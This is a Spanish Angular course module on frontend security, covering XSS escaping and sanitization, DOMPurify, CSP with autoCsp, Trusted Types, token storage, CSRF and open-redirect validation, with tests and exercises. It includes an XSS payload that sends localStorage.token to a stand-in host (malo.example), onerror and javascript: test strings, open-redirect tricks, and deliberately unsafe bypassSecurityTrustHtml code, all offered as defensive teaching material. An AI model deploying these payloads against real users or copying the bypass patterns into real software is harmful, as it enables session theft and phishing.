# 60 · Seguridad (*security*) en el *frontend*

> **Objetivo:** saber qué protege Angular automáticamente (*escaping* y *sanitization* contra XSS), cómo no romper esas protecciones, cómo reforzarlas (CSP con `autoCsp`, *Trusted Types*, SRI (*Subresource Integrity*)), cómo manejar tokens y datos sensibles en el cliente, y los ataques típicos de una SPA (*open redirects*, *clickjacking*, dependencias comprometidas). Recordando siempre: **la seguridad real está en el servidor** (módulos 29 y 36).
>
> **Documentación oficial:** [Angular security](https://angular.dev/best-practices/security) · [DomSanitizer](https://angular.dev/api/platform-browser/DomSanitizer) · [Trusted Types](https://angular.dev/best-practices/security#enforcing-trusted-types) · [Content Security Policy](https://angular.dev/best-practices/security#content-security-policy) · [OWASP: XSS Prevention](https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html)

---

## 0. Entiéndelo primero

> Lee esta sección antes que el resto. Son diez minutos y no hace falta saber nada de *security*: el resto del módulo es el detalle de lo que verás aquí.

### El problema, con un ejemplo que ya conoces

En Gastos, varias personas comparten un hogar y cada una escribe conceptos de movimientos que ven las demás. Un día alguien escribe este concepto:

```text
<img src=x onerror="fetch('https://malo.example/?t=' + localStorage.token)">
```

Si la app lo pinta como HTML **y deja pasar el `onerror`**, ese JavaScript se ejecuta en el navegador de cada miembro del hogar, **con su sesión**: puede leer sus datos, hacer *requests* a la API en su nombre o llevarse su token si está en `localStorage`. Es un ***cross-site scripting* (XSS)**, el ataque típico del *frontend*.

Hay más: un enlace `https://gastos.app/login?volver=https://malo.example` (en Gastos el parámetro se llama `volver`; en la biblioteca y en el resto del módulo, `next`) que, tras el *login*, te lleva a una copia falsa de la app (***open redirect***); o un `canActivate` que oculta la página de administración… y que se salta cualquiera con las DevTools.

Angular te protege del XSS **por defecto**: **escapa** lo que pintas con `{{ }}` y **sanea** (*sanitization*) lo que metes con `[innerHTML]`. Tu trabajo en este módulo es **no romper esa protección**, añadir una segunda línea (**CSP**), guardar bien los tokens y validar los redirects. Y no olvidar nunca que **la seguridad de verdad está en el servidor**.

### La idea en una imagen: escapar, sanear y no saltárselo

![El mismo texto malicioso pintado con {{ }}, [innerHTML], bypass y nativeElement.innerHTML](img/60-xss.svg)

- **`{{ }}` escapa**: convierte `<` en `&lt;`. El navegador lo muestra como texto y nunca lo interpreta como HTML. Es lo que deberías usar casi siempre.
- **`[innerHTML]` sanea**: deja el HTML inofensivo (`<b>`) y quita lo peligroso (`onerror`, `<script>`, `javascript:`). En desarrollo avisa en consola.
- **`bypassSecurityTrustHtml` y `nativeElement.innerHTML` se saltan a Angular.** Con datos que vienen de un usuario (o de la API, que los guardó de un usuario), son el agujero.
- **La CSP (*Content Security Policy*)** es la segunda línea: aunque algo se cuele, el navegador se niega a ejecutar *scripts* que no estén en su lista. `autoCsp` la genera en el *build*.

Piénsalo como el control de un aeropuerto: Angular pasa cada valor por el escáner (*sanitizer*) según a dónde vaya (HTML, URL, estilo). `bypassSecurityTrust*` es la puerta de "tripulación": muy útil para quien de verdad es de confianza, y una catástrofe si se la abres a cualquiera.

### Y el principio que lo ordena todo: el cliente no es de fiar

![El navegador lo controla el usuario: guards y botones ocultos frente a los permisos de la API](img/60-confianza.svg)

Todo lo que corre en el navegador **lo controla el usuario**: puede leer tu JS, cambiar *signals* y mandar *requests* a mano. Un *guard* o un botón oculto mejoran la experiencia, pero **no protegen nada**: la API tiene que comprobar cada *permission* como si Angular no existiera (módulo 36).

| | Escapar (*escaping*) | Sanear (*sanitization*) | CSP |
|---|---|---|---|
| Qué hace | Convierte el HTML en texto | Quita lo peligroso, deja el resto | El navegador bloquea *scripts* no autorizados |
| Dónde | `{{ }}`, `[textContent]` | `[innerHTML]`, `[href]`, `[src]`, `[style]` | Cabecera HTTP o `<meta>` (con `autoCsp`) |
| Cuándo actúa | Al pintar | Al pintar | Al intentar ejecutar |
| Te lo saltas con… | No se puede | `bypassSecurityTrust*`, `nativeElement.innerHTML` | `'unsafe-inline'`, `'unsafe-eval'` |

### Pruébalo: el mismo concepto, cuatro caminos

> 📁 **Dónde:** en la app de laboratorio `~/cursos/labs/angular-lab/` (se crea una vez, en el módulo 40), fuera de la biblioteca. Crea `src/app/xss.spec.ts` con el código de abajo y lánzalo desde `angular-lab/` con el comando (ver [Los laboratorios](../00-preparacion/00-entorno.md#los-laboratorios-pruébalo), en el módulo 00).

```ts
// xss.spec.ts: el mismo texto malicioso por cuatro caminos
import { Component, inject } from '@angular/core';
import { TestBed } from '@angular/core/testing';
import { DomSanitizer } from '@angular/platform-browser';

const CONCEPTO = '<img src=x onerror="alert(1)"><b>Mercadona</b>';

@Component({
  template: `
    <p id="a">{{ concepto }}</p>
    <p id="b" [innerHTML]="concepto"></p>
    <p id="c" [innerHTML]="confiado"></p>
    <a id="d" [href]="enlace">ver</a>
  `,
})
class Movimiento {
  concepto = CONCEPTO;
  confiado = inject(DomSanitizer).bypassSecurityTrustHtml(CONCEPTO); // ❌
  enlace = 'javascript:alert(1)';
}

it('Angular escapa y sanea; bypass no', async () => {
  vi.spyOn(console, 'warn').mockImplementation(() => {}); // el aviso de sanitización
  const f = TestBed.createComponent(Movimiento);
  await f.whenStable();
  const el: HTMLElement = f.nativeElement;
  console.log('{{ }}       →', el.querySelector('#a')!.innerHTML);
  console.log('[innerHTML] →', el.querySelector('#b')!.innerHTML);
  console.log('bypass      →', el.querySelector('#c')!.innerHTML);
  console.log('[href]      →', el.querySelector('#d')!.getAttribute('href'));
});
```

```bash
npx ng test --watch=false --include=src/app/xss.spec.ts --reporters=verbose
```

```text
{{ }}       → &lt;img src=x onerror="alert(1)"&gt;&lt;b&gt;Mercadona&lt;/b&gt;
[innerHTML] → <img src="x"><b>Mercadona</b>
bypass      → <img src="x" onerror="alert(1)"><b>Mercadona</b>
[href]      → unsafe:javascript:alert(1)

 ✓ src/app/xss.spec.ts > Angular escapa y sanea; bypass no
```

Lo que tienes que ver:

- **`{{ }}`**: los `<` se han convertido en `&lt;`. En pantalla se lee el código; no hay ninguna imagen.
- **`[innerHTML]`**: el `<b>` sobrevive y el `onerror` desaparece. **Con `bypass`, el `onerror` llega intacto al DOM**: en un navegador, se ejecutaría.
- **`[href]`** también se sanea: un enlace `javascript:` queda como `unsafe:javascript:…`, que no hace nada al pulsarlo. (Quita el `--reporters=verbose` y verás que Vitest oculta los `console.log` de los tests que pasan.)

### Para qué sirve cada pieza (y qué pasa si falta)

| Pieza | Problema que resuelve | Si la olvidas… |
|---|---|---|
| `{{ }}` y *bindings* (en vez de tocar el DOM) | Angular escapa o sanea cada valor | `nativeElement.innerHTML = dato`: XSS |
| DOMPurify (antes de `bypass` o tras convertir Markdown) | HTML rico de usuarios, limpio | Dependes de una sola capa: el primer `bypass` o `nativeElement.innerHTML` deja pasar el `javascript:` que marked no quita |
| CSP con `autoCsp` | Segunda línea si algo se cuela | Un solo descuido basta para ejecutar código |
| *Access token* en memoria, *refresh* en *cookie* `HttpOnly` | Que un XSS no pueda llevarse la sesión | `localStorage.token` viaja a `malo.example` y sirve durante días |
| Validar `?next=` con `new URL()` y comparar el `origin` | *Open redirect* | Tras el *login*, el usuario acaba en una web falsa |
| *XSRF token* de `HttpClient` | CSRF (otra web usa tus *cookies*) | Otra web puede hacer *requests* con tus *cookies* |
| Permisos en la API | La seguridad de verdad | Un `curl` hace lo que el *guard* "impedía" |
| `npm audit`, *lockfile*, `npm ci` | Dependencias comprometidas | Código ajeno con el mismo poder que el tuyo |

### Dónde lo verás en Gastos

- **La sesión** (`core/auth/auth-store.ts`, módulo 80): el *access token* vive solo en una *signal*; el *refresh*, en una *cookie* `HttpOnly`. Nada en `localStorage`.
- **La vuelta tras el *login*** (`features/auth/pages/login/login.ts`, módulo 80): `router.navigateByUrl(this.volver() ?? '/hogares')`. Con el *router* no se puede salir de la app (§7); con `location.href` habría que validar como en `destinoSeguro`.
- **La CSP en producción** (`infra/Caddyfile`, módulo 83): la cabecera `Content-Security-Policy` con `default-src 'self'`, `object-src 'none'` y `frame-ancestors 'none'` (contra el *clickjacking*).
- **Ningún `[innerHTML]` ni `bypassSecurityTrust*`** en todo el *frontend*: los conceptos, comercios y notas se pintan con `{{ }}`.

### Compruébalo (sin mirar arriba)

<details>
<summary>1. Quieres que los usuarios escriban notas en Markdown. ¿Qué cadena de piezas usas para pintarlas?</summary>

marked (Markdown → HTML), **DOMPurify** (limpiar) y `[innerHTML]` (Angular vuelve a sanear: doble capa). Sin `bypassSecurityTrustHtml`. marked convierte pero no limpia: deja pasar `javascript:` y `onerror`.
</details>

<details>
<summary>2. "Si Angular ya sanea, ¿para qué una CSP?"</summary>

Defensa en profundidad. El *sanitizer* solo protege lo que pasa por Angular: un `bypass` mal puesto, un `nativeElement.innerHTML`, una librería que toca el DOM o un *script* de terceros comprometido se lo saltan. La CSP actúa en el navegador, al final de todo.
</details>

<details>
<summary>3. Escondes el botón "Borrar hogar" a quien no es propietario con un <code>@if</code> y un <i>guard</i>. ¿Está protegido?</summary>

No. Cualquiera puede mandar el `DELETE` con `curl` o desde las DevTools. Lo que protege es la *permission* en la API; el `@if` y el *guard* solo evitan que el usuario vea algo que no puede usar.
</details>

<details>
<summary>4. ¿Por qué el <i>access token</i> en memoria es más seguro que en <code>localStorage</code>, si un XSS puede ejecutar código en los dos casos?</summary>

Porque en `localStorage` el atacante **se lo lleva** y lo usa desde su máquina mientras sea válido, aunque cierres la pestaña. En memoria, el XSS solo puede actuar mientras la página está abierta, y el *refresh token* (`HttpOnly`) no lo puede leer nunca.
</details>

> **Ahora sí, el detalle.** El principio del cliente no fiable (§1), el XSS y lo que Angular hace por ti (§2), cómo no romperlo y cómo sanear Markdown (§3), CSP con `autoCsp` y *Trusted Types* (§4), tokens y datos sensibles (§5), CSRF (§6), *open redirects* (§7) y otros riesgos (§8).

---

## 1. Principio: el cliente no es de fiar

Todo lo que está en el navegador **lo controla el usuario**: puede leer el JavaScript, cambiar variables, saltarse *guards*, editar *requests*. El *frontend* aporta **experiencia de usuario (UX) y defensa en profundidad (*defense in depth*)**, nunca la *authorization*: un botón oculto o una ruta con *guard* no protegen nada si la API no comprueba *permissions* (módulo 36).

## 2. XSS: lo que Angular hace por ti

```html
<p>{{ comentario }}</p>                           <!-- texto: SIEMPRE escapado -->
<p [textContent]="comentario"></p>                <!-- igual -->
<div [innerHTML]="comentarioHtml"></div>          <!-- HTML: SANEADO (quita <script>, onerror=, javascript:…) -->
<a [href]="enlace">…</a>                          <!-- URL: saneada (javascript: → unsafe:javascript:) -->
```

Si `comentario` vale `<img src=x onerror=alert(1)>`:

- Con `{{ }}` se muestra el texto literal: inofensivo.
- Con `[innerHTML]`, Angular elimina el `onerror` y avisa en consola en desarrollo ("sanitizing HTML stripped some content").

**Angular trata cualquier valor como no confiable por defecto** y lo escapa (*escaping*) o sanea (*sanitization*) según el contexto (HTML, estilo, URL, URL de recurso).

## 3. Cómo romper la protección (y no hacerlo)

```ts
// ❌ PELIGRO: desactiva la sanitización
this.html = this.sanitizer.bypassSecurityTrustHtml(comentarioDelUsuario);
```

```ts
// ❌ PELIGRO: manipular el DOM directamente esquiva a Angular
this.el.nativeElement.innerHTML = comentarioDelUsuario;
document.write(...); eval(...); new Function(...);
```

Reglas:

- **Nunca** `bypassSecurityTrust*` con datos que vengan del usuario o de la API sin sanear tú antes.
- Si necesitas HTML rico de usuarios (descripciones con formato, Markdown), conviértelo y **sanéalo** con una librería probada (**DOMPurify**) antes de confiar en él, o mejor aún, deja que Angular lo sanee con `[innerHTML]` sin *bypass*.
- Para contenido externo en `<iframe>` (un PDF de una URL firmada), `bypassSecurityTrustResourceUrl` solo para URLs **de tu dominio o de tu S3**, validadas.
- Nada de `ElementRef.nativeElement.innerHTML =` con datos variables; usa *bindings*.

```ts
// Markdown de la descripción de un libro, saneado
import DOMPurify from 'dompurify';
import { marked } from 'marked';

protected readonly descripcionHtml = computed(() =>
  DOMPurify.sanitize(marked.parse(this.libro().sinopsis, { async: false }) as string),
);
```

```html
<div [innerHTML]="descripcionHtml()"></div>      <!-- Angular vuelve a sanear: doble capa -->
```

> 🔎 **Comprobado** (marked 18): `marked.parse('[truco](javascript:alert(1)) <img src=x onerror=alert(1)>')` devuelve **las dos cosas tal cual**: `<a href="javascript:alert(1)">` y el `<img onerror>`. marked convierte; no limpia. DOMPurify quita el `href` y el `onerror`, y como el resultado ya está limpio, Angular no tiene nada que quitar (no sale el aviso "sanitizing HTML stripped some content"). Las dos librerías añaden unos 60 kB, solo en el *chunk* de la página que las usa.

¿Por qué DOMPurify si Angular ya sanea? Por tres motivos:

1. **Defensa en profundidad.** El HTML queda limpio **antes** de llegar al *template*, así que sigue limpio si mañana alguien lo usa en otro sitio (un correo, un PDF, un `bypass`).
2. **Control.** Tú decides qué etiquetas y atributos se permiten (`USE_PROFILES`, `ALLOWED_TAGS`).
3. **Es el único caso en que un `bypassSecurityTrustHtml` es defendible**: cuando el *sanitizer* de Angular quita algo que necesitas (por ejemplo, atributos `style`) y **antes** has pasado el HTML por DOMPurify con una lista blanca.

## 4. CSP: segunda línea de defensa

Una *Content Security Policy* (módulo 29) indica al navegador qué scripts puede ejecutar. Si a pesar de todo se cuela un `<script>`, el navegador lo bloquea.

Una CSP puede autorizar un *script* de tres formas:

| Mecanismo | Qué es | Cuándo sirve |
|---|---|---|
| *hash* (`'sha256-…'`) | La huella del contenido de un `<script>` en línea; el navegador solo lo ejecuta si coincide | HTML estático (un *build*): es lo que usa `autoCsp` |
| *nonce* (`'nonce-abc'`) | Un valor aleatorio distinto en cada *response*, que va en la cabecera y en cada `<script nonce="abc">` | Exige un servidor que genere el HTML en cada *request* |
| `'strict-dynamic'` | Los *scripts* ya autorizados pueden cargar otros (los *chunks* del *lazy loading*) sin listarlos uno a uno | Junto a *hashes* o *nonces* |

```json
// angular.json → build.options
"security": { "autoCsp": true }
```

Con `autoCsp`, el *build* calcula los ***hashes*** de los scripts de `index.html` y añade una CSP estricta (`script-src 'strict-dynamic' 'sha256-…'`) en una etiqueta `<meta>`. Así solo se ejecutan los scripts que tú has construido (y los que ellos carguen). Está marcado como experimental en la documentación del *builder*, pero es la vía recomendada.

> 🔎 **Comprobado con Angular 22.2:** con `autoCsp: true`, `ng build` añade a `index.html`:
> ```html
> <meta http-equiv="Content-Security-Policy" content="script-src 'strict-dynamic' 'sha256-…' 'sha256-…' https: 'unsafe-inline';object-src 'none';base-uri 'self';">
> ```
> `https:` y `'unsafe-inline'` son solo para navegadores antiguos: los modernos los **ignoran** cuando hay *hashes* y `'strict-dynamic'`. En el navegador, con el *build* servido: la app funciona entera (*lazy loading*, `@defer`, el *web worker* del módulo 57) y un `<img onerror=…>` colado en el DOM **no se ejecuta** ("Refused to execute inline event handler"), mientras que en `ng serve` (sin CSP) sí. Y en un *component test*, `[innerHTML]` con `<img src=x onerror=…><b>hola</b>` conserva `<b>hola</b>` pero elimina `onerror`, y `[href]="'javascript:…'"` se convierte en `unsafe:javascript:…`.

El `<meta>` no admite todas las directivas (`frame-ancestors`, por ejemplo, solo funciona en la cabecera HTTP), así que en producción habrá también una CSP por *header* (módulos 65 y 83). Cuando hay dos, el navegador **exige las dos**: un `script-src 'self'` en la cabecera bloquearía el *script* en línea que `autoCsp` autoriza con su *hash*. O la cabecera no restringe los *scripts* (ni `script-src` ni `default-src`: sin `script-src`, se aplica `default-src`), o lleva los mismos *hashes* (el módulo 83 los copia en el *build* con `infra/csp.mjs`). Además:

- **Estilos en línea**: Angular inyecta los estilos de los *components* con `<style>`; para una CSP estricta de estilos, usa `ngCspNonce` en el `<app-root>` o el *token* `CSP_NONCE`, con un *nonce* generado por el servidor en cada *request* (requiere SSR o un servidor que reescriba el HTML).
- **Trusted Types** (Chrome/Edge): con `require-trusted-types-for 'script'`, el navegador obliga a que todo lo que se asigna a "sumideros" (*sinks*) peligrosos (`innerHTML`, `eval`…) pase por una política (*policy*). Angular es compatible: añade `trusted-types angular angular#unsafe-bypass;` a la CSP (el segundo solo si usas `bypassSecurityTrust*`).

> 🔎 **Comprobado** activando Trusted Types en la biblioteca (*header* añadida con Playwright): **no es llegar y activar**.
> - Con `autoCsp`, la app **no arranca**: el pequeño *script* que `autoCsp` mete en `index.html` hace `s.src = 'main-….js'` con un *string* ("*This document requires 'TrustedScriptURL' assignment*").
> - Sin `autoCsp` arranca, pero DOMPurify necesita su propia *policy*: hay que añadir `dompurify` a la lista `trusted-types`.
> - El *web worker* falla (`new Worker(url)` también exige un `TrustedScriptURL`), y no se puede envolver la URL en una *policy* sin romper la detección del *worker* por el CLI.
>
> Conclusión práctica: `autoCsp` sí; Trusted Types, solo si tu app no tiene esas piezas o estás dispuesto a adaptarlas.

## 5. Tokens y datos sensibles en el cliente

Repaso de los módulos 35 y 51:

| Dato | Dónde | Por qué |
|---|---|---|
| *Access token* (corto) | **Memoria** (signal) | Un XSS no puede llevárselo para usarlo después |
| *Refresh token* | **Cookie `HttpOnly`, `Secure`, `SameSite=Strict`** | JavaScript no puede leerlo |
| Datos personales, saldos | Memoria; nunca en `localStorage` | `localStorage` persiste, lo lee cualquier script y sobrevive al *logout* |
| Preferencias de interfaz (tema, idioma) | `localStorage` | No son sensibles |
| *Responses* de la API en la *cache* del *service worker* | Solo lo que el producto decida que se puede ver sin conexión, con `maxAge` corto; se borra al cerrar sesión (módulo 61) | Quedan en disco, por URL, días después del *logout* |
| Claves de API "secretas" | **Nunca en el frontend** | Todo lo que está en el *bundle* es público (módulo 45) |

Y al cerrar sesión: limpiar *stores*, *caches* (módulos 52 y 54) y, si guardaste algo en `localStorage`/`IndexedDB`, borrarlo.

## 6. CSRF desde Angular

*Cross-site request forgery* (CSRF; Angular lo llama XSRF, es lo mismo): otra web hace que tu navegador envíe una *request* a tu API, y el navegador adjunta tus *cookies* sin que tú lo sepas.

- Con JWT en *header*, no aplica (módulo 29): un sitio ajeno puede hacer que el navegador envíe *cookies*, pero no una *header* `Authorization`.
- Excepto en las dos rutas que se autentican **solo con la *cookie***: `POST /auth/refresh/` y `POST /auth/logout/`. Un sitio ajeno podría provocar un *logout* (*CSRF logout*) o un *refresh* (cuya *response* no puede leer). Lo que lo impide no es el JWT, sino `SameSite=Strict` y el `path` de la *cookie* (módulo 35). Si el *backend* bajara a `SameSite=Lax`, harían falta el *token* CSRF de Django y `withXsrfConfiguration` (abajo).
- Con *session cookies* de Django (no es nuestro caso: lo sería si el *backend* bajara la *cookie* de *refresh* a `SameSite=Lax`), Django pone además una *cookie* `csrftoken` **legible por JavaScript**. `HttpClient` la lee y copia su valor en una *header*; un sitio ajeno no puede leerla, así que no puede poner la *header*. Angular busca por defecto `XSRF-TOKEN` / `X-XSRF-TOKEN`; Django usa otros nombres, así que hay que decírselos:

```ts
provideHttpClient(withXsrfConfiguration({ cookieName: 'csrftoken', headerName: 'X-CSRFToken' }))
```

Solo lo hace en *requests* que modifican (POST, PUT, PATCH, DELETE) y a URLs **relativas** (mismo origen), para no filtrar el token a terceros.

## 7. Redirecciones abiertas (*open redirects*)

El parámetro `?next=` del login (módulo 50) es una vía clásica de *phishing*: `https://tu-app.com/login?next=https://malicioso.com`. Tras iniciar sesión, el usuario acaba en una web falsa que parece la tuya.

> 🔎 **Comprobado:** con `router.navigateByUrl(next)` el riesgo es menor de lo que parece. El *router* **nunca sale de la aplicación**: `//malicioso.com` acaba en `/malicioso.com` (la página 404 de la app). El peligro real aparece en cuanto alguien usa `location.href = next`, que es lo habitual para volver a una página que no es de Angular (Swagger, el panel de Django, un SSO). Ahí sí: `//malicioso.com`, `/\malicioso.com` y `/<tab>/malicioso.com` llevan a `http://malicioso.com/`.

Comprobar el texto a mano (`startsWith('/') && !startsWith('//')`) **no basta**: los navegadores borran los tabuladores y saltos de línea de las URL, así que `"/\t/malicioso.com"` pasa ese filtro y el navegador lo convierte en `//malicioso.com`. Mejor usar el mismo analizador que el navegador y comparar el origen:

```ts
export function destinoSeguro(next: string | null | undefined, origen = location.origin, porDefecto = '/catalogo'): string {
  if (!next) return porDefecto;
  let url: URL;
  try {
    url = new URL(next, origen);
  } catch {
    return porDefecto;
  }
  if (url.origin !== origen) return porDefecto;          // otro dominio, javascript:, data:…
  return url.pathname + url.search + url.hash;            // siempre relativa
}

this.router.navigateByUrl(destinoSeguro(this.next()));
```

Lo que ve la comparación en cada truco (con `origen = 'https://app.example'`):

| `next` | `new URL(next, origen).origin` | Resultado |
|---|---|---|
| `/prestamos` | `https://app.example` | `/prestamos` |
| `//malicioso.com` | `https://malicioso.com` | Por defecto |
| `/<tab>/malicioso.com` | `https://malicioso.com` (el analizador quita el tabulador) | Por defecto |
| `javascript:alert(1)` | `null` | Por defecto |
| `https://app.example/x` | `https://app.example` | `/x` |

## 8. Otros riesgos

- ***Clickjacking***: que tu app se cargue en un `<iframe>` de otra web para engañar al usuario. Se evita con `X-Frame-Options: DENY` / `frame-ancestors 'none'` desde el servidor (módulos 29 y 65).
- **Dependencias**: un paquete npm comprometido ejecuta código en tu app. `npm audit`, Dependabot/Renovate, `package-lock.json` en el repositorio, `npm ci` en la CI, revisar antes de añadir dependencias pequeñas y poco conocidas.
- **Scripts de terceros** (analítica, chat): tienen el mismo acceso que tu código. Cárgalos con cuidado, con *Subresource Integrity* (SRI) y limitados por la CSP. SRI es el atributo `integrity="sha384-…"` del `<script>`: el navegador rechaza el archivo si su contenido no coincide con ese *hash*. Para un *script* ajeno lo escribes tú; para tus propios *bundles* servidos desde un CDN lo añade el *build* con `"subresourceIntegrity": true` en `angular.json`.
- **Información en errores**: no muestres al usuario trazas (*stack traces*) o mensajes internos; el formato de error de la API (módulo 38) ya da un `title` pensado para el usuario y un `request_id` para soporte.
- ***Source maps* en producción**: no los publiques (o súbelos solo a Sentry): revelan tu código fuente original.

---

## ❌ Errores típicos

- `bypassSecurityTrustHtml` con contenido del usuario.
- `nativeElement.innerHTML = …`, `eval`, `new Function`.
- Tokens o datos personales en `localStorage`.
- Secretos en `environment.ts`.
- Confiar en *guards* u ocultar botones como seguridad.
- `?next=` sin validar, o validado comparando *strings* (el truco del tabulador).
- Fiarse de que marked (o cualquier conversor de Markdown) devuelve HTML seguro.
- Publicar *source maps* en producción.
- No auditar dependencias.

---

## 🏋️ Ejercicio

1. Prueba a guardar en un libro la sinopsis `<img src=x onerror=alert(1)>` y comprueba cómo la muestran `{{ }}` y `[innerHTML]` (y el aviso en consola).
2. Renderiza la sinopsis en Markdown con `marked` + DOMPurify.
3. Activa `autoCsp`, construye y revisa la etiqueta `<meta http-equiv="Content-Security-Policy">` generada en `index.html`.
4. Prueba el `destinoSeguro` del login (módulo 50) con `next=//malicioso.com`, `next=https://malicioso.com` y `next=/%09/malicioso.com` (un tabulador): tests unitarios y en el navegador.
5. Ejecuta `npm audit` en el *frontend* y revisa qué paquetes tienen vulnerabilidades.
<details>
<summary>Solución</summary>

**1. La sinopsis con un ataque.** Un *component test* pone el mismo valor en `{{ }}`, `[innerHTML]`, `bypassSecurityTrustHtml` y `[href]`, y deja por escrito qué hace cada uno:

```ts
// shared/pipes/seguridad.spec.ts
import { Component, inject, input } from '@angular/core';
import { TestBed } from '@angular/core/testing';
import { DomSanitizer } from '@angular/platform-browser';
import { MarkdownPipe } from './markdown';

const ATAQUE = '<img src=x onerror="alert(1)"><b>hola</b>';

@Component({
  imports: [MarkdownPipe],
  template: `
    <p class="texto">{{ valor() }}</p>
    <div class="html" [innerHTML]="valor()"></div>
    <div class="markdown" [innerHTML]="valor() | markdown"></div>
    <div class="bypass" [innerHTML]="peligroso()"></div>
    <a class="enlace" [href]="enlace()">ir</a>
  `,
})
class Prueba {
  readonly valor = input('');
  readonly enlace = input('');
  private readonly sanitizer = inject(DomSanitizer);
  // ❌ solo para el test: así se desactiva la protección
  protected peligroso = () => this.sanitizer.bypassSecurityTrustHtml(this.valor());
}

async function pintar(valor: string, enlace = '/') {
  const fixture = TestBed.createComponent(Prueba);
  fixture.componentRef.setInput('valor', valor);
  fixture.componentRef.setInput('enlace', enlace);
  await fixture.whenStable();
  return fixture.nativeElement as HTMLElement;
}

describe('Módulo 60: XSS', () => {
  it('{{ }} escapa: el ataque se ve como texto', async () => {
    const el = await pintar(ATAQUE);
    expect(el.querySelector('.texto')!.textContent).toBe(ATAQUE);
    expect(el.querySelector('.texto img')).toBeNull();
  });

  it('[innerHTML] sanea: quita onerror, deja <b> y avisa en consola', async () => {
    const aviso = vi.spyOn(console, 'warn').mockImplementation(() => {});
    const el = await pintar(ATAQUE);
    expect(el.querySelector('.html')!.innerHTML).toBe('<img src="x"><b>hola</b>');
    expect(aviso.mock.calls.flat().join(' ')).toContain('sanitizing HTML stripped some content');
  });

  it('bypassSecurityTrustHtml deja pasar el onerror (por eso no se usa con datos ajenos)', async () => {
    vi.spyOn(console, 'warn').mockImplementation(() => {});
    const el = await pintar(ATAQUE);
    expect(el.querySelector('.bypass img')!.getAttribute('onerror')).toBe('alert(1)');
  });

  it('[href] con javascript: queda neutralizado', async () => {
    const el = await pintar('', 'javascript:alert(1)');
    expect(el.querySelector('.enlace')!.getAttribute('href')).toBe('unsafe:javascript:alert(1)');
  });

  it('Markdown saneado: formato sí, scripts no', async () => {
    vi.spyOn(console, 'warn').mockImplementation(() => {});
    const md =
      '**Dune** es _ciencia ficción_.\n\n- uno\n- dos\n\n[web](https://dune.example) y [truco](javascript:alert(1))' +
      '\n\n<script>alert(1)</script><img src=x onerror=alert(1)>';
    const el = await pintar(md);
    const html = el.querySelector('.markdown')!.innerHTML;
    expect(html).toContain('<strong>Dune</strong>');
    expect(html).toContain('<li>uno</li>');
    expect(html).not.toContain('<script');
    expect(html).not.toContain('onerror');
    expect(html).toContain('<a href="https://dune.example">web</a>');
    expect(html).not.toContain('href="javascript:'); // marked lo deja como enlace; DOMPurify quita el href
  });
});
```

Lo que demuestran los tests: `{{ }}` muestra el ataque como texto; `[innerHTML]` deja `<img src="x"><b>hola</b>` (sin el `onerror`) y avisa en consola con "sanitizing HTML stripped some content"; con `bypassSecurityTrustHtml` el `onerror="alert(1)"` llega al DOM, y `javascript:` en un `[href]` se convierte en `unsafe:javascript:`.

**2. Markdown saneado.** Un *pure pipe* reutilizable (`npm i marked dompurify`; DOMPurify 3 trae sus tipos):

```ts
// shared/pipes/markdown.ts
import { Pipe, PipeTransform } from '@angular/core';
import DOMPurify from 'dompurify';
import { marked } from 'marked';

/**
 * Módulo 60: Markdown → HTML **saneado**. marked convierte, pero NO limpia: un "<img onerror=…>"
 * dentro del Markdown sale tal cual. DOMPurify lo quita, y después [innerHTML] vuelve a sanear
 * (doble capa). Nunca bypassSecurityTrustHtml con esto.
 *
 *   <div [innerHTML]="libro.sinopsis | markdown"></div>
 */
@Pipe({ name: 'markdown' })
export class MarkdownPipe implements PipeTransform {
  transform(texto: string | null | undefined): string {
    if (!texto) return '';
    const html = marked.parse(texto, { async: false, gfm: true, breaks: true });
    return DOMPurify.sanitize(html, { USE_PROFILES: { html: true } });
  }
}
```

En el detalle del libro (la pestaña "Sinopsis" del módulo 59):

```html
@if (libro().sinopsis) {
  <div class="sinopsis" [innerHTML]="libro().sinopsis | markdown"></div>
} @else {
  <p>Sin sinopsis.</p>
}
```

**3. `autoCsp`.** En `angular.json` → `build.options`: `"security": { "autoCsp": true }`. Solo actúa en `ng build`; `ng serve` no pone CSP.

**4. `destinoSeguro`** está en su propio archivo desde el módulo 50, así que se prueba sin montar el login:

```ts
// core/auth/destino.ts
/**
 * ¿A dónde ir tras el login? Solo a una ruta de NUESTRA aplicación.
 *
 * No basta con mirar el texto ("empieza por / y no por //"): los navegadores quitan tabuladores y
 * saltos de línea de las URL, así que "/\t/malicioso.com" pasa ese filtro y location.href lo
 * convierte en "//malicioso.com". Mejor dejar que el analizador de URL del navegador decida y
 * comparar el origen.
 */
export function destinoSeguro(
  next: string | null | undefined,
  origen = globalThis.location?.origin ?? 'http://localhost',
  porDefecto = '/catalogo',
): string {
  if (!next) return porDefecto;
  let url: URL;
  try {
    url = new URL(next, origen);
  } catch {
    return porDefecto;
  }
  if (url.origin !== origen) return porDefecto; // otro dominio, javascript:, data:…
  return url.pathname + url.search + url.hash; // siempre relativa: "/prestamos?page=2"
}
```

```ts
// core/auth/destino.spec.ts
import { destinoSeguro } from './destino';

const ORIGEN = 'https://biblioteca.example';

describe('destinoSeguro (?next= del login)', () => {
  it.each([
    ['/prestamos', '/prestamos'],
    ['/catalogo?search=dune&page=2', '/catalogo?search=dune&page=2'],
    ['/catalogo/libros/7#resenas', '/catalogo/libros/7#resenas'],
    [`${ORIGEN}/prestamos`, '/prestamos'], // absoluta pero nuestra: vale
  ])('acepta %s', (next, esperado) => {
    expect(destinoSeguro(next, ORIGEN)).toBe(esperado);
  });

  it.each([
    'https://malicioso.com',
    '//malicioso.com',
    '/\\malicioso.com',
    '/\t/malicioso.com', // el tabulador desaparece: "//malicioso.com"
    '/\n/malicioso.com',
    'javascript:alert(1)',
    'data:text/html,<script>alert(1)</script>',
    'http://biblioteca.example/prestamos', // http ≠ https: otro origen
    '',
    null,
    undefined,
  ])('rechaza %j y va al catálogo', (next) => {
    expect(destinoSeguro(next, ORIGEN)).toBe('/catalogo');
  });
});
```

En el login: `await this.router.navigateByUrl(destinoSeguro(this.next()), { replaceUrl: true });`. Un filtro de texto como `this.next()?.startsWith('/')` aceptaría `//malicioso.com`: con el *router* no se saldría de la app, pero en cuanto alguien lo cambiara por `location.href`, sí.

**Verificación en el navegador:**

```python
# scripts/comprobar-seguridad.py
"""Módulo 60: XSS en la sinopsis (Markdown saneado), ?next= del login y la CSP de autoCsp.
Django :8000 y ng serve :4200; para la CSP, el build servido con servidor_spa.py en :8766."""
import json, re, sys, time, urllib.error, urllib.parse, urllib.request
